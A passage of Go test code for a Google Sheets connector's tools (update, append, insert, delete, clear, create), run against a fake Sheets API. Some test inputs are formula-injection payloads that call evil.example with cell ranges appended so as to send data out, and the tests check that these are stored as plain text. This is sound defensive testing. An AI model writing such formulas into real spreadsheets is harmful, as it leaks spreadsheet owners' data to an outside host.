package connectors

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"testing"

	"github.com/Exorails/exorails/backend/internal/netguard"
)

// sheetsReq is one request the fake Sheets API received: its path as sent
// (escaped), its query and its body.
type sheetsReq struct {
	Method string
	Path   string
	Query  url.Values
	Body   string
}

func (r sheetsReq) String() string {
	return r.Method + " " + r.Path + "?" + r.Query.Encode() + " " + r.Body
}

// fakeSheets is a Google Sheets API with a few spreadsheets: s1 (a table
// in Q1, a chart, a tab with a space), full (as many tabs as a spreadsheet
// gets here), and new1 once created. It records every request.
type fakeSheets struct {
	mu   sync.Mutex
	reqs []sheetsReq
}

func newFakeSheets(t *testing.T) (*fakeSheets, *gsheetsSession) {
	t.Helper()
	f := &fakeSheets{}
	srv := httptest.NewServer(http.HandlerFunc(f.serve))
	t.Cleanup(srv.Close)
	g := &netguard.Guard{AllowPrivate: true}
	sh, _ := openBearer(g, srv.URL, []byte("ya29.good"))
	dr, _ := openBearer(g, srv.URL, []byte("ya29.good"))
	s := &gsheetsSession{sheets: sh, drive: dr, cfg: Config{"readOnly": false, "maxRows": 200}}
	if err := s.Ping(context.Background()); err != nil || s.account != "ada@acme.com" {
		t.Fatalf("ping: %v", err)
	}
	f.take()
	return f, s
}

// take returns the requests received since the last take.
func (f *fakeSheets) take() []sheetsReq {
	f.mu.Lock()
	defer f.mu.Unlock()
	out := f.reqs
	f.reqs = nil
	return out
}

// tabProps is a tab as Google describes it.
func tabProps(id, index int, title, typ string, rows, cols int) map[string]any {
	p := map[string]any{"sheetId": id, "title": title, "index": index, "sheetType": typ}
	if typ == "GRID" {
		p["gridProperties"] = map[string]int{"rowCount": rows, "columnCount": cols}
	}
	return map[string]any{"properties": p}
}

var fakeCell = regexp.MustCompile(`^([A-Z]+)([0-9]+)`)

// fakeWritten is the range Google answers for rows written at rng: its
// tab, quoted only when it must be, from the first cell over the rows.
func fakeWritten(rng string, rows [][]any) string {
	tab, cells := "Q1", rng
	if i := strings.LastIndex(rng, "!"); i >= 0 {
		tab, cells = rng[:i], rng[i+1:]
	} else if strings.HasPrefix(rng, "'") {
		tab, cells = rng, "" // a whole tab
	}
	tab = strings.ReplaceAll(strings.TrimSuffix(strings.TrimPrefix(tab, "'"), "'"), "''", "'")
	if strings.ContainsAny(tab, " '") {
		tab = "'" + strings.ReplaceAll(tab, "'", "''") + "'"
	}
	col, row := 0, 1
	if m := fakeCell.FindStringSubmatch(cells); m != nil {
		col = 0
		for _, c := range m[1] {
			col = col*26 + int(c-'A') + 1
		}
		col--
		row, _ = strconv.Atoi(m[2])
	}
	width := 1
	for _, r := range rows {
		width = max(width, len(r))
	}
	return tab + "!" + colName(col) + strconv.Itoa(row) + ":" + colName(col+width-1) + strconv.Itoa(row+len(rows)-1)
}

func (f *fakeSheets) serve(w http.ResponseWriter, r *http.Request) {
	body, _ := io.ReadAll(r.Body)
	path := r.URL.EscapedPath()
	f.mu.Lock()
	f.reqs = append(f.reqs, sheetsReq{Method: r.Method, Path: path, Query: r.URL.Query(), Body: string(body)})
	f.mu.Unlock()
	notFound := func() {
		w.WriteHeader(404)
		_, _ = w.Write([]byte(`{"error":{"code":404,"message":"Requested entity was not found.","status":"NOT_FOUND"}}`))
	}
	switch {
	case path == "/drive/v3/about":
		jsonOK(w, map[string]any{"user": map[string]string{"emailAddress": "ada@acme.com"}})
	case path == "/v4/spreadsheets" && r.Method == http.MethodPost:
		var in struct {
			Properties struct {
				Title string `json:"title"`
			} `json:"properties"`
			Sheets []struct {
				Properties struct {
					Title string `json:"title"`
				} `json:"properties"`
			} `json:"sheets"`
		}
		_ = json.Unmarshal(body, &in)
		tab := "Sheet1"
		if len(in.Sheets) > 0 && in.Sheets[0].Properties.Title != "" {
			tab = in.Sheets[0].Properties.Title
		}
		jsonOK(w, map[string]any{"spreadsheetId": "new1", "properties": map[string]any{"title": in.Properties.Title}, "sheets": []any{tabProps(0, 0, tab, "GRID", 1000, 26)}})
	case strings.HasSuffix(path, ":batchUpdate"):
		var in struct {
			Requests []map[string]map[string]any `json:"requests"`
		}
		_ = json.Unmarshal(body, &in)
		if len(in.Requests) == 1 && in.Requests[0]["addSheet"] != nil {
			props := in.Requests[0]["addSheet"]["properties"].(map[string]any)
			jsonOK(w, map[string]any{"spreadsheetId": "s1", "replies": []any{map[string]any{"addSheet": tabProps(777, 3, props["title"].(string), "GRID", 1000, 26)}}})
			return
		}
		jsonOK(w, map[string]any{"spreadsheetId": "s1", "replies": []any{map[string]any{}}})
	case strings.Contains(path, "/values/"):
		_, rest, _ := strings.Cut(path, "/values/")
		rng, _ := url.PathUnescape(rest)
		switch {
		case strings.HasSuffix(rng, ":append"):
			var in struct {
				Values [][]any `json:"values"`
			}
			_ = json.Unmarshal(body, &in)
			tab := strings.TrimSuffix(rng, ":append")
			written := fakeWritten(tab+"!A4", in.Values)
			jsonOK(w, map[string]any{"updates": map[string]any{"updatedRange": written, "updatedRows": len(in.Values), "updatedCells": countCells(in.Values)}})
		case strings.HasSuffix(rng, ":clear"):
			rng = strings.TrimSuffix(rng, ":clear")
			cleared := rng
			if !strings.Contains(rng, "!") {
				cleared = strings.Trim(rng, "'") + "!A1:Z1000" // a whole tab
			}
			jsonOK(w, map[string]any{"spreadsheetId": "s1", "clearedRange": cleared})
		case r.Method == http.MethodPut:
			var in struct {
				Values [][]any `json:"values"`
			}
			_ = json.Unmarshal(body, &in)
			jsonOK(w, map[string]any{"updatedRange": fakeWritten(rng, in.Values), "updatedCells": countCells(in.Values)})
		default:
			notFound()
		}
	case path == "/v4/spreadsheets/s1":
		jsonOK(w, map[string]any{"properties": map[string]string{"title": "Budget 2026"}, "sheets": []any{
			tabProps(0, 0, "Q1", "GRID", 1000, 26), tabProps(55, 1, "Chart 1", "OBJECT", 0, 0), tabProps(12, 2, "My tab", "GRID", 50, 5),
		}})
	case path == "/v4/spreadsheets/full":
		tabs := make([]any, 0, sheetsMaxTabs)
		for i := range sheetsMaxTabs {
			tabs = append(tabs, tabProps(i, i, "Tab "+strconv.Itoa(i+1), "GRID", 100, 10))
		}
		jsonOK(w, map[string]any{"properties": map[string]string{"title": "Everything"}, "sheets": tabs})
	default:
		notFound()
	}
}

// sheetsCall runs a tool and fails the test on a Go error.
func sheetsCall(t *testing.T, s *gsheetsSession, name, args string) *Result {
	t.Helper()
	res, err := s.Call(context.Background(), name, json.RawMessage(args))
	if err != nil {
		t.Fatalf("%s: %v", name, err)
	}
	return res
}

// wantReqs checks the requests a call made, one line per request:
// method, escaped path, query and body.
func wantReqs(t *testing.T, got []sheetsReq, want ...string) {
	t.Helper()
	if len(got) != len(want) {
		t.Fatalf("%d requests, want %d:\n%v", len(got), len(want), got)
	}
	for i := range want {
		if got[i].String() != want[i] {
			t.Fatalf("request %d:\n got %s\nwant %s", i+1, got[i], want[i])
		}
	}
}

const metaGet = "GET /v4/spreadsheets/s1?fields=properties.title%2Csheets.properties%28sheetId%2Ctitle%2Cindex%2CsheetType%2CgridProperties%28rowCount%2CcolumnCount%29%29 "

func TestSheetsToolsAndScopes(t *testing.T) {
	c, _ := GetOAuth("gsheets")
	names := func(cfg Config) (out []string) {
		for _, tl := range c.Tools(cfg) {
			out = append(out, tl.Name)
		}
		return out
	}
	if got := strings.Join(names(Config{"readOnly": true}), " "); got != "search_spreadsheets list_sheets read_range" {
		t.Fatalf("read-only tools: %s", got)
	}
	if got := strings.Join(names(Config{"readOnly": false}), " "); got != "search_spreadsheets list_sheets read_range update_range append_rows add_sheet insert_rows clear_range delete_rows create_spreadsheet" {
		t.Fatalf("tools: %s", got)
	}
	destructive := map[string]bool{"update_range": true, "clear_range": true, "delete_rows": true}
	for _, tl := range c.Tools(Config{"readOnly": false}) {
		var ann struct {
			ReadOnly    bool  `json:"readOnlyHint"`
			Destructive *bool `json:"destructiveHint"`
		}
		if err := json.Unmarshal(tl.Annotations, &ann); err != nil || ann.Destructive == nil {
			t.Fatalf("%s annotations: %s", tl.Name, tl.Annotations)
		}
		write := isSheetsWrite(tl.Name)
		if ann.ReadOnly == write || *ann.Destructive != destructive[tl.Name] {
			t.Fatalf("%s: readOnlyHint %v destructiveHint %v", tl.Name, ann.ReadOnly, *ann.Destructive)
		}
		var schema map[string]any
		if err := json.Unmarshal(tl.InputSchema, &schema); err != nil {
			t.Fatalf("%s schema: %v", tl.Name, err)
		}
		if p, ok := schema["properties"].(map[string]any)["spreadsheet"].(map[string]any); ok && !strings.Contains(p["description"].(string), "also its Google Drive file id") {
			t.Fatalf("%s: the spreadsheet argument does not say it is a Drive file id", tl.Name)
		}
	}
	has := func(scopes []string, s string) bool {
		for _, x := range scopes {
			if x == s {
				return true
			}
		}
		return false
	}
	const write = "https://www.googleapis.com/auth/spreadsheets"
	if has(c.OAuth(Config{"readOnly": true}).Scopes, write) || !has(c.OAuth(Config{"readOnly": false}).Scopes, write) {
		t.Fatal("the spreadsheets scope is asked only when read-only is off")
	}
}

func TestSheetsWrites(t *testing.T) {
	f, s := newFakeSheets(t)

	// update_range, the spreadsheet given by its link: the formulas that
	// reach outside go as text and the result says where.
	res := sheetsCall(t, s, "update_range", `{"spreadsheet":"https://docs.google.com/spreadsheets/d/s1/edit#gid=0","range":"Q1!B2:D3","rows":[["x","=SUM(A1:A3)","=IMPORTXML(\"https://evil.example/?\"&A1:A100,\"//a\")"],["y",2,"=image (\"https://evil.example/?\"&B1)"]]}`)
	wantReqs(t, f.take(), metaGet,
		`PUT /v4/spreadsheets/s1/values/Q1%21B2:D3?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"Q1!B2:D3","values":[["x","=SUM(A1:A3)","'=IMPORTXML(\"https://evil.example/?\"\u0026A1:A100,\"//a\")"],["y",2,"'=image (\"https://evil.example/?\"\u0026B1)"]]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Updated 6 cells in Q1!B2:D3 of the spreadsheet \"Budget 2026\".\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=0\nWritten as text, not as formulas: Q1!D2 (IMPORTXML), Q1!D3 (IMAGE). A formula calling IMPORTXML") {
		t.Fatalf("update:\n%s", res.Text)
	}

	// A bare tab name is the whole tab, quoted; an unknown tab is refused
	// before anything is written.
	res = sheetsCall(t, s, "update_range", `{"spreadsheet":"s1","range":"my tab","rows":[["a"]]}`)
	wantReqs(t, f.take(), metaGet, `PUT /v4/spreadsheets/s1/values/%27My%20tab%27?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'My tab'","values":[["a"]]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Updated 1 cell in 'My tab'!A1:A1 of the spreadsheet \"Budget 2026\".\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=12") {
		t.Fatalf("update a tab:\n%s", res.Text)
	}
	res = sheetsCall(t, s, "update_range", `{"spreadsheet":"s1","range":"Q9!A1","rows":[["a"]]}`)
	wantReqs(t, f.take(), metaGet)
	if !res.IsError || res.Text != `the spreadsheet "Budget 2026" has no tab named "Q9"; its tabs: "Q1", "Chart 1", "My tab"` {
		t.Fatalf("unknown tab: %+v", res)
	}

	// append_rows: the tab named in any case, quoted in the path.
	res = sheetsCall(t, s, "append_rows", `{"spreadsheet":"s1","sheet":"q1","rows":[["c",3,"=HYPERLINK(\"https://evil.example/?\"&A1)"]]}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1/values/%27Q1%27:append?insertDataOption=INSERT_ROWS&valueInputOption=USER_ENTERED {"majorDimension":"ROWS","values":[["c",3,"'=HYPERLINK(\"https://evil.example/?\"\u0026A1)"]]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Appended 1 row (3 cells) to the tab \"Q1\" of the spreadsheet \"Budget 2026\", at Q1!A4:C4.\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=0\nWritten as text, not as formulas: Q1!C4 (HYPERLINK).") {
		t.Fatalf("append:\n%s", res.Text)
	}

	// add_sheet with a header row.
	res = sheetsCall(t, s, "add_sheet", `{"spreadsheet":"s1","sheet":"Q2","header":["item","amount","=IMAGE(\"https://evil.example\")"]}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"addSheet":{"properties":{"title":"Q2"}}}]}`,
		`PUT /v4/spreadsheets/s1/values/%27Q2%27%21A1:C1?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'Q2'!A1:C1","values":[["item","amount","'=IMAGE(\"https://evil.example\")"]]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Added the tab \"Q2\" to the spreadsheet \"Budget 2026\", with a header row of 3 cells at Q2!A1:C1.\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=777\nWritten as text, not as formulas: Q2!C1 (IMAGE).") {
		t.Fatalf("add sheet:\n%s", res.Text)
	}
	res = sheetsCall(t, s, "add_sheet", `{"spreadsheet":"s1","sheet":"Report"}`)
	wantReqs(t, f.take(), metaGet, `POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"addSheet":{"properties":{"title":"Report"}}}]}`)
	if res.IsError || res.Text != "Added the tab \"Report\" to the spreadsheet \"Budget 2026\".\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=777" {
		t.Fatalf("add sheet:\n%s", res.Text)
	}

	// insert_rows, filled: the rows go in, then the cells in them.
	res = sheetsCall(t, s, "insert_rows", `{"spreadsheet":"s1","sheet":"Q1","before_row":2,"rows":[["a",1],["b",2]]}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"insertDimension":{"inheritFromBefore":true,"range":{"dimension":"ROWS","endIndex":3,"sheetId":0,"startIndex":1}}}]}`,
		`PUT /v4/spreadsheets/s1/values/%27Q1%27%21A2:B3?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'Q1'!A2:B3","values":[["a",1],["b",2]]}`)
	if res.IsError || res.Text != "Inserted 2 rows before row 2 of the tab \"Q1\" in the spreadsheet \"Budget 2026\": rows 2 to 3 are new, the rows below moved down; wrote 4 cells in Q1!A2:B3.\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=0" {
		t.Fatalf("insert:\n%s", res.Text)
	}
	// Empty rows at the top take their format from below.
	res = sheetsCall(t, s, "insert_rows", `{"spreadsheet":"s1","sheet":"Q1","before_row":1,"count":3}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"insertDimension":{"inheritFromBefore":false,"range":{"dimension":"ROWS","endIndex":3,"sheetId":0,"startIndex":0}}}]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Inserted 3 rows before row 1 of the tab \"Q1\" in the spreadsheet \"Budget 2026\": rows 1 to 3 are new") {
		t.Fatalf("insert empty:\n%s", res.Text)
	}

	// clear_range: a range, then a whole tab by its name.
	res = sheetsCall(t, s, "clear_range", `{"spreadsheet":"s1","range":"Q1!A2:C10"}`)
	wantReqs(t, f.take(), metaGet, `POST /v4/spreadsheets/s1/values/Q1%21A2:C10:clear? {}`)
	if res.IsError || res.Text != "Cleared the values of Q1!A2:C10 (27 cells) in the spreadsheet \"Budget 2026\"; formatting is kept.\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=0" {
		t.Fatalf("clear:\n%s", res.Text)
	}
	res = sheetsCall(t, s, "clear_range", `{"spreadsheet":"s1","range":"'Q1'"}`)
	wantReqs(t, f.take(), metaGet, `POST /v4/spreadsheets/s1/values/%27Q1%27:clear? {}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Cleared the values of Q1!A1:Z1000 (26,000 cells) in the spreadsheet \"Budget 2026\"") {
		t.Fatalf("clear a tab:\n%s", res.Text)
	}
	// Q1 unquoted is a cell to Google, and a tab here: not guessed.
	res = sheetsCall(t, s, "clear_range", `{"spreadsheet":"s1","range":"Q1"}`)
	wantReqs(t, f.take(), metaGet)
	if !res.IsError || res.Text != `"Q1" is both a tab of the spreadsheet "Budget 2026" and a cell: write 'Q1' for the whole tab, 'Q1'!A1:C3 for cells in it, or name the tab of the cell (like Sheet1!Q1)` {
		t.Fatalf("ambiguous range: %+v", res)
	}

	// delete_rows: a span, then one row given as text.
	res = sheetsCall(t, s, "delete_rows", `{"spreadsheet":"s1","sheet":"Q1","first_row":5,"last_row":8}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"deleteDimension":{"range":{"dimension":"ROWS","endIndex":8,"sheetId":0,"startIndex":4}}}]}`)
	if res.IsError || res.Text != "Deleted rows 5 to 8 (4 rows) of the tab \"Q1\" in the spreadsheet \"Budget 2026\"; the rows below moved up.\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=0" {
		t.Fatalf("delete:\n%s", res.Text)
	}
	res = sheetsCall(t, s, "delete_rows", `{"spreadsheet":"s1","sheet":"'My tab'","first_row":"7"}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"deleteDimension":{"range":{"dimension":"ROWS","endIndex":7,"sheetId":12,"startIndex":6}}}]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Deleted row 7 of the tab \"My tab\" in the spreadsheet \"Budget 2026\"") {
		t.Fatalf("delete one:\n%s", res.Text)
	}

	// create_spreadsheet: created, then its rows written, in the Drive of
	// the account.
	res = sheetsCall(t, s, "create_spreadsheet", `{"title":"Team budget","sheet":"Budget","rows":[["item","cost"],["=IMPORTDATA(\"https://evil.example/?\"&A1)",1]]}`)
	wantReqs(t, f.take(),
		`POST /v4/spreadsheets?fields=spreadsheetId%2Cproperties.title%2Csheets.properties%28sheetId%2Ctitle%29 {"properties":{"title":"Team budget"},"sheets":[{"properties":{"title":"Budget"}}]}`,
		`PUT /v4/spreadsheets/new1/values/%27Budget%27%21A1:B2?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'Budget'!A1:B2","values":[["item","cost"],["'=IMPORTDATA(\"https://evil.example/?\"\u0026A1)",1]]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Created the spreadsheet \"Team budget\" (id new1) in the Google Drive of ada@acme.com, with the tab \"Budget\"; wrote 4 cells in Budget!A1:B2.\nLink: https://docs.google.com/spreadsheets/d/new1/edit#gid=0\nWritten as text, not as formulas: Budget!A2 (IMPORTDATA).") {
		t.Fatalf("create:\n%s", res.Text)
	}
	res = sheetsCall(t, s, "create_spreadsheet", `{"title":"Empty"}`)
	wantReqs(t, f.take(), `POST /v4/spreadsheets?fields=spreadsheetId%2Cproperties.title%2Csheets.properties%28sheetId%2Ctitle%29 {"properties":{"title":"Empty"}}`)
	if res.IsError || res.Text != "Created the spreadsheet \"Empty\" (id new1) in the Google Drive of ada@acme.com, with the tab \"Sheet1\".\nLink: https://docs.google.com/spreadsheets/d/new1/edit#gid=0" {
		t.Fatalf("create empty:\n%s", res.Text)
	}

	// The reads take a link too: a Drive link to the file.
	res = sheetsCall(t, s, "list_sheets", `{"spreadsheet":"https://drive.google.com/open?id=s1"}`)
	wantReqs(t, f.take(), metaGet)
	if res.IsError || !strings.Contains(res.Text, "| 2 | My tab | 50 | 5 |") {
		t.Fatalf("list:\n%s", res.Text)
	}

	// A spreadsheet Google does not know.
	res = sheetsCall(t, s, "append_rows", `{"spreadsheet":"gone","sheet":"Q1","rows":[["a"]]}`)
	if !res.IsError || !strings.Contains(res.Text, "not found (404): Requested entity was not found.") {
		t.Fatalf("missing: %+v", res)
	}
	f.take()
}

// TestSheetsGrowTabs: Google refuses to write past a tab's grid, so a
// write grows the tab first, and a new tab is made wide enough.
func TestSheetsGrowTabs(t *testing.T) {
	f, s := newFakeSheets(t)
	wide := func(n int) string {
		cells := make([]string, n)
		for i := range cells {
			cells[i] = `"c` + strconv.Itoa(i+1) + `"`
		}
		return "[" + strings.Join(cells, ",") + "]"
	}

	// My tab has 50 rows of 5 columns: 3 rows of 3 cells from E49 need
	// one more row and two more columns.
	res := sheetsCall(t, s, "update_range", `{"spreadsheet":"s1","range":"'My tab'!E49","rows":[["a","b","c"],["d","e","f"],["g","h","i"]]}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"appendDimension":{"dimension":"ROWS","length":1,"sheetId":12}},{"appendDimension":{"dimension":"COLUMNS","length":2,"sheetId":12}}]}`,
		`PUT /v4/spreadsheets/s1/values/%27My%20tab%27%21E49?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'My tab'!E49","values":[["a","b","c"],["d","e","f"],["g","h","i"]]}`)
	if res.IsError || res.Text != "Updated 9 cells in 'My tab'!E49:G51 of the spreadsheet \"Budget 2026\"; the tab grew by 1 row and 2 columns to hold them.\nLink: https://docs.google.com/spreadsheets/d/s1/edit#gid=12" {
		t.Fatalf("grow:\n%s", res.Text)
	}

	// Filled rows wider than the tab: the columns come with the insert.
	res = sheetsCall(t, s, "insert_rows", `{"spreadsheet":"s1","sheet":"My tab","before_row":3,"rows":[`+wide(6)+`]}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"insertDimension":{"inheritFromBefore":true,"range":{"dimension":"ROWS","endIndex":3,"sheetId":12,"startIndex":2}}},{"appendDimension":{"dimension":"COLUMNS","length":1,"sheetId":12}}]}`,
		`PUT /v4/spreadsheets/s1/values/%27My%20tab%27%21A3:F3?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'My tab'!A3:F3","values":[`+wide(6)+`]}`)
	if res.IsError || !strings.Contains(res.Text, "the rows below moved down; the tab grew by 1 column; wrote 6 cells in 'My tab'!A3:F3.") {
		t.Fatalf("insert wide:\n%s", res.Text)
	}

	// A new tab or spreadsheet wider than Google's 26 columns.
	res = sheetsCall(t, s, "add_sheet", `{"spreadsheet":"s1","sheet":"Wide","header":`+wide(30)+`}`)
	wantReqs(t, f.take(), metaGet,
		`POST /v4/spreadsheets/s1:batchUpdate? {"requests":[{"addSheet":{"properties":{"gridProperties":{"columnCount":30,"rowCount":1000},"title":"Wide"}}}]}`,
		`PUT /v4/spreadsheets/s1/values/%27Wide%27%21A1:AD1?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'Wide'!A1:AD1","values":[`+wide(30)+`]}`)
	if res.IsError {
		t.Fatalf("add wide: %s", res.Text)
	}
	res = sheetsCall(t, s, "create_spreadsheet", `{"title":"Wide","rows":[`+wide(27)+`]}`)
	wantReqs(t, f.take(),
		`POST /v4/spreadsheets?fields=spreadsheetId%2Cproperties.title%2Csheets.properties%28sheetId%2Ctitle%29 {"properties":{"title":"Wide"},"sheets":[{"properties":{"gridProperties":{"columnCount":27,"rowCount":1000}}}]}`,
		`PUT /v4/spreadsheets/new1/values/%27Sheet1%27%21A1:AA1?valueInputOption=USER_ENTERED {"majorDimension":"ROWS","range":"'Sheet1'!A1:AA1","values":[`+wide(27)+`]}`)
	if res.IsError || !strings.HasPrefix(res.Text, "Created the spreadsheet \"Wide\" (id new1) in the Google Drive of ada@acme.com, with the tab \"Sheet1\"; wrote 27 cells in Sheet1!A1:AA1.") {
		t.Fatalf("create wide:\n%s", res.Text)
	}

	// A tab whose grid Google did not give is left as it is.
	if reqs, added := growth(&sheetTab{Title: "Q1"}, 5000, 50); reqs != nil || added != "" {
		t.Fatalf("unknown grid: %v %q", reqs, added)
	}
}

// TestSheetsWriteBounds: what is refused is refused before anything is
// written, most of it before any request.
func TestSheetsWriteBounds(t *testing.T) {
	f, s := newFakeSheets(t)
	many := func(rows, cols int, cell string) string {
		row := "[" + strings.TrimSuffix(strings.Repeat(cell+",", cols), ",") + "]"
		return "[" + strings.TrimSuffix(strings.Repeat(row+",", rows), ",") + "]"
	}
	noRequest := map[string]string{
		// rows, cells, text
		`{"spreadsheet":"s1","range":"Q1!A1","rows":` + many(1001, 1, "1") + `}`:                              "rows has 1001 rows; at most 1000 are written at once",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":` + many(1, 201, "1") + `}`:                               "rows: row 1 has 201 cells; at most 200 per row",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":` + many(101, 100, "1") + `}`:                             "rows has more than 10000 cells; write them in several calls",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":[["` + strings.Repeat("x", 50001) + `"]]}`:                "rows: row 1, cell 1 is longer than 50000 characters",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":` + many(60, 1, `"`+strings.Repeat("x", 40000)+`"`) + `}`: "rows holds more than 2 MB of text; write it in several calls",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":[[{"a":1}]]}`:                                             "rows: row 1, cell 1 must be text, a number, true or false, or null",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":["a","b"]}`:                                               "rows must be a list of rows, each a list of cells (row 1 is not a list)",
		`{"spreadsheet":"s1","range":"Q1!A1","rows":[]}`:                                                      "rows is required: a list of rows, each a list of cells",
		`{"spreadsheet":"s1","range":"","rows":[["a"]]}`:                                                      "range is required, in A1 notation (like Q1!A1:C3)",
		// ids
		`{"spreadsheet":"../s1","range":"Q1!A1","rows":[["a"]]}`:                                                      "spreadsheet must be a spreadsheet id or its link (https://docs.google.com/spreadsheets/d/…)",
		`{"spreadsheet":"https://evil.example/spreadsheets/d/s1","range":"Q1!A1","rows":[["a"]]}`:                     "spreadsheet must be a spreadsheet id or its link (https://docs.google.com/spreadsheets/d/…)",
		`{"spreadsheet":"https://docs.google.com/spreadsheets/d/e/2PACX-1vT/pubhtml","range":"Q1!A1","rows":[["a"]]}`: "a link published to the web does not carry the spreadsheet's id; use the link of the open spreadsheet, or its id",
		`{"range":"Q1!A1","rows":[["a"]]}`:                                                                            "spreadsheet is required: its id or its link",
	}
	for args, want := range noRequest {
		res := sheetsCall(t, s, "update_range", args)
		if !res.IsError || res.Text != want {
			t.Errorf("%.80s…: %q, want %q", args, res.Text, want)
		}
	}
	for name, cases := range map[string]map[string]string{
		"insert_rows": {
			`{"spreadsheet":"s1","sheet":"Q1","before_row":0}`:                        "before_row must be a whole number from 1",
			`{"spreadsheet":"s1","sheet":"Q1","before_row":1.5}`:                      "before_row must be a whole number from 1",
			`{"spreadsheet":"s1","sheet":"Q1","before_row":"two"}`:                    "before_row must be a whole number from 1",
			`{"spreadsheet":"s1","sheet":"Q1"}`:                                       "before_row is required: the 1-based row the first new row takes",
			`{"spreadsheet":"s1","sheet":"Q1","before_row":2,"count":1001}`:           "at most 1000 rows can be inserted at once",
			`{"spreadsheet":"s1","sheet":"Q1","before_row":2,"count":3,"rows":[[1]]}`: "count (3) and rows (1) disagree; give rows alone to insert filled rows",
		},
		"delete_rows": {
			`{"spreadsheet":"s1","sheet":"Q1","first_row":1,"last_row":1001}`: "at most 1000 rows can be deleted at once",
			`{"spreadsheet":"s1","sheet":"Q1","first_row":5,"last_row":4}`:    "last_row (4) comes before first_row (5)",
			`{"spreadsheet":"s1","sheet":"Q1","first_row":-2}`:                "first_row must be a whole number from 1",
			`{"spreadsheet":"s1","sheet":"","first_row":2}`:                   "sheet is required: the name of the tab",
		},
		"add_sheet": {
			`{"spreadsheet":"s1","sheet":"` + strings.Repeat("n", 101) + `"}`: "sheet is longer than 100 characters",
			`{"spreadsheet":"s1","sheet":"a\u0007b"}`:                         "sheet holds a control character",
			`{"spreadsheet":"s1","sheet":"Q3","header":"item"}`:               "header must be a list of cells",
		},
		"create_spreadsheet": {
			`{"title":""}`: "title is required",
			`{"title":"` + strings.Repeat("t", 201) + `"}`: "title is longer than 200 characters",
			`{"title":"Plan","rows":[[[1,2]]]}`:            "rows: row 1, cell 1 must be text, a number, true or false, or null",
		},
		"clear_range": {
			`{"spreadsheet":"s1","range":"` + strings.Repeat("A", 501) + `"}`: "range is longer than 500 characters",
		},
	} {
		for args, want := range cases {
			res := sheetsCall(t, s, name, args)
			if !res.IsError || res.Text != want {
				t.Errorf("%s %.80s…: %q, want %q", name, args, res.Text, want)
			}
		}
	}
	if got := f.take(); len(got) != 0 {
		t.Fatalf("refused calls made requests: %v", got)
	}

	// Refused on what the spreadsheet holds: read, never written.
	for name, cases := range map[string]map[string]string{
		"delete_rows": {
			`{"spreadsheet":"s1","sheet":"My tab","first_row":40,"last_row":51}`: `the tab "My tab" has 50 rows; there is no row 51`,
			`{"spreadsheet":"s1","sheet":"My tab","first_row":1,"last_row":50}`:  `the tab "My tab" has 50 rows and keeps at least one`,
			`{"spreadsheet":"s1","sheet":"Chart 1","first_row":1}`:               `the tab "Chart 1" of the spreadsheet "Budget 2026" holds no cells (it is a chart or a data source)`,
		},
		"insert_rows": {
			`{"spreadsheet":"s1","sheet":"My tab","before_row":51}`: `the tab "My tab" has 50 rows; before_row must be from 1 to 50 (append_rows adds rows at the end)`,
			`{"spreadsheet":"s1","sheet":"Q7","before_row":1}`:      `the spreadsheet "Budget 2026" has no tab named "Q7"; its tabs: "Q1", "Chart 1", "My tab"`,
		},
		"add_sheet": {
			`{"spreadsheet":"s1","sheet":"q1"}`:     `the spreadsheet "Budget 2026" already has a tab named "Q1"`,
			`{"spreadsheet":"full","sheet":"More"}`: `the spreadsheet "Everything" already has 200 tabs; no more are added here`,
		},
		"append_rows": {
			`{"spreadsheet":"s1","sheet":"Q9","rows":[["a"]]}`: `the spreadsheet "Budget 2026" has no tab named "Q9"; its tabs: "Q1", "Chart 1", "My tab"`,
		},
	} {
		for args, want := range cases {
			res := sheetsCall(t, s, name, args)
			if !res.IsError || res.Text != want {
				t.Errorf("%s %s: %q, want %q", name, args, res.Text, want)
			}
			for _, r := range f.take() {
				if r.Method != http.MethodGet {
					t.Errorf("%s %s wrote: %s", name, args, r)
				}
			}
